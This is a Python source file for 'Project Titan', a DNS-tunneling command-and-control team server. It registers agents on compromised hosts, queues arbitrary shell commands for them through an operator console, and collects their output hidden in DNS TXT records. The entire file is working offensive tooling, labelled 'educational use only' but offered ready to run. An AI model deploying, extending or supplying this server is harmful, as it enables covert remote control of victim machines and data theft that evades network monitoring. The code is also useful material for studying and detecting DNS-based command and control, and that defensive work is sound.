"""
Project Titan - APT-Grade C2 Server (Team Server)
==================================================
A Command & Control server using DNS Tunneling for covert communication.
All commands and responses are encoded within DNS TXT record queries.

EDUCATIONAL USE ONLY - Unauthorized access to computer systems is illegal.
"""

import socket
import base64
import threading
import json
from datetime import datetime
from cryptography.fernet import Fernet
from dnslib import DNSRecord, RR, QTYPE, TXT, A
from dnslib.server import DNSServer, BaseResolver

# ==================== CONFIGURATION ====================
DNS_PORT = 5353
C2_DOMAIN = "titan.local"
ENCRYPTION_KEY = Fernet.generate_key()
cipher = Fernet(ENCRYPTION_KEY)

# ==================== AGENT REGISTRY ====================
agents = {}
task_queue = {}

class Agent:
    def __init__(self, agent_id, hostname, ip, os_info):
        self.id = agent_id
        self.hostname = hostname
        self.ip = ip
        self.os = os_info
        self.first_seen = datetime.now()
        self.last_seen = datetime.now()
        self.tasks = []
        self.results = []

    def to_dict(self):
        return {
            "id": self.id,
            "hostname": self.hostname,
            "ip": self.ip,
            "os": self.os,
            "first_seen": str(self.first_seen),
            "last_seen": str(self.last_seen)
        }

# ==================== DNS RESOLVER (C2 LOGIC) ====================
class TitanResolver(BaseResolver):
    """
    Custom DNS Resolver that handles C2 communication via DNS queries.
    - Subdomain encodes: {action}.{agent_id}.{data}.titan.local
    - Response is encoded in TXT records
    """
    
    def resolve(self, request, handler):
        reply = request.reply()
        qname = str(request.q.qname).rstrip('.')
        
        if C2_DOMAIN in qname:
            parts = qname.replace(f".{C2_DOMAIN}", "").split(".")
            
            if len(parts) >= 2:
                action = parts[0]
                agent_id = parts[1]
                data = ".".join(parts[2:]) if len(parts) > 2 else ""
                
                response_data = self.handle_c2_action(action, agent_id, data, handler.client_address[0])
                
                # Encode response in TXT record
                encoded_response = base64.b64encode(response_data.encode()).decode()
                reply.add_answer(RR(request.q.qname, QTYPE.TXT, rdata=TXT(encoded_response), ttl=60))
            else:
                reply.add_answer(RR(request.q.qname, QTYPE.A, rdata=A("127.0.0.1"), ttl=60))
        else:
            reply.add_answer(RR(request.q.qname, QTYPE.A, rdata=A("127.0.0.1"), ttl=60))
        
        return reply

    def handle_c2_action(self, action, agent_id, data, client_ip):
        """Process C2 actions from agents"""
        
        if action == "register":
            # Agent registration: register.{agent_id}.{base64_info}.titan.local
            try:
                info = json.loads(base64.b64decode(data).decode())
                agent = Agent(agent_id, info.get("hostname"), client_ip, info.get("os"))
                agents[agent_id] = agent
                task_queue[agent_id] = []
                print(f"[+] New Agent Registered: {agent_id} ({info.get('hostname')})")
                return "REGISTERED"
            except Exception as e:
                return f"ERROR:{str(e)}"
        
        elif action == "beacon":
            # Agent checking in for tasks
            if agent_id in agents:
                agents[agent_id].last_seen = datetime.now()
                
                if agent_id in task_queue and task_queue[agent_id]:
                    task = task_queue[agent_id].pop(0)
                    encrypted_task = cipher.encrypt(json.dumps(task).encode()).decode()
                    return f"TASK:{encrypted_task}"
                return "NOP"
            return "UNREGISTERED"
        
        elif action == "result":
            # Agent returning command results
            if agent_id in agents:
                try:
                    decrypted_data = cipher.decrypt(data.encode()).decode()
                    result = json.loads(decrypted_data)
                    agents[agent_id].results.append(result)
                    print(f"[*] Result from {agent_id}: {result.get('output', '')[:100]}...")
                    return "ACK"
                except:
                    return "DECRYPT_ERROR"
            return "UNREGISTERED"
        
        return "UNKNOWN_ACTION"

# ==================== OPERATOR CONSOLE ====================
def operator_console():
    """Interactive console for the operator to manage agents"""
    print("\n" + "="*60)
    print("  PROJECT TITAN - APT C2 TEAM SERVER")
    print("  DNS Tunneling Command & Control Framework")
    print("="*60)
    print(f"[*] Encryption Key: {ENCRYPTION_KEY.decode()}")
    print(f"[*] DNS Server running on port {DNS_PORT}")
    print("[*] Commands: list, interact <id>, task <id> <cmd>, exit\n")
    
    while True:
        try:
            cmd = input("Titan> ").strip()
            
            if cmd == "list":
                if agents:
                    print("\n[+] Active Agents:")
                    for aid, agent in agents.items():
                        print(f"    {aid} | {agent.hostname} | {agent.ip} | Last: {agent.last_seen}")
                else:
                    print("[-] No agents registered.")
            
            elif cmd.startswith("task "):
                parts = cmd.split(" ", 2)
                if len(parts) >= 3:
                    agent_id, task_cmd = parts[1], parts[2]
                    if agent_id in agents:
                        task = {"type": "shell", "command": task_cmd}
                        task_queue[agent_id].append(task)
                        print(f"[+] Task queued for {agent_id}: {task_cmd}")
                    else:
                        print("[-] Agent not found.")
            
            elif cmd.startswith("results "):
                agent_id = cmd.split(" ")[1]
                if agent_id in agents:
                    for r in agents[agent_id].results:
                        print(f"\n--- Result ---\n{r.get('output', 'No output')}")
            
            elif cmd == "exit":
                print("[*] Shutting down...")
                break
            
            elif cmd:
                print(f"[-] Unknown command: {cmd}")
                
        except KeyboardInterrupt:
            print("\n[*] Use 'exit' to quit.")

# ==================== MAIN ====================
def main():
    resolver = TitanResolver()
    server = DNSServer(resolver, port=DNS_PORT, address="0.0.0.0", tcp=False)
    
    print(f"[*] Starting Titan C2 DNS Server on port {DNS_PORT}...")
    server.start_thread()
    
    operator_console()
    
    server.stop()

if __name__ == "__main__":
    main()
